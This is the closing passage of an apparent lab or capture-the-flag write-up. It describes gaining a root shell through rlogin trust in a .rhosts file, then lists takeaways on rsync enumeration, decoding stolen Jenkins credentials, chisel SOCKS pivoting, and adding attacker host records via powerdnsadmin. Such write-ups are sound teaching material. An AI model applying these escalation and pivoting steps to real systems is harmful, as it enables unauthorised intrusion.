   0 lrwxrwxrwx  1 root root    9 May  1  2024 .mysql_history -> /dev/null
4.0K -rw-r--r--  1 root root  161 Jul  9  2019 .profile
4.0K -r--------  1 root root   35 May  1  2024 .rhosts
4.0K -rw-r-----  1 root root   33 Apr 15  2025 root.txt
4.0K drwxr-xr-x  6 root root 4.0K Jul 22  2025 scripts
4.0K drwx------  4 root root 4.0K May  1  2024 snap
4.0K drwx------  2 root root 4.0K May  1  2024 .ssh
   0 -rw-r--r--  1 root root    0 May  1  2024 .sudo_as_admin_successful


```
As you can see since our host is listed as one of the subdomains from `.rhosts` we can successfully run `sudo rlogin <IP>` and gain a root shell on the base-level OS with `root.txt` sitting in `/root`. pwned.

>[!note]
>rlogin always runs under the username from which it is called. Since, in this particular lab, we are trying to escalate as root, using sudo was enough. In some other cases you may have to make a new user on your attack machine in order to rlogin as the user that has permissions on the target to do so.





## Final Thoughts
>[!Takeaways]
>- Whenever you see the rsuite (rsync, rlogin, rsh, etc.) see if you can enumerate shares unathenticated via rsync
>- Always lookout for password decoders that are relevant to the app you steal the creds from (i.e. jenkins, etc.)
>- the existence of `.rhosts` on a system is a good indication that `rlogin` has some valid entries. it is essentially the sudoers file of rsuite.
>- whenever you get a `filtered` response in your nmap, that doesn't mean that it's not a real service. be sure to revisit those whenever you get initial access as they are most likely only available internally.
>- chisel dynamic reverse via SOCKS is your friend and much more convenient for enumerating multiple open internal services than doing standalone reverse tunneling. SSH dynamic tunneling when you have to use that over downloading chisel binaries to a target.
>- whenever you encounter a `powerdnsadmin` server, try to connect to it and see if you can add entries for your attack machine as host records, especially if there is a pre-existing rhosts file that happen to have unused or writeable host entries in them.

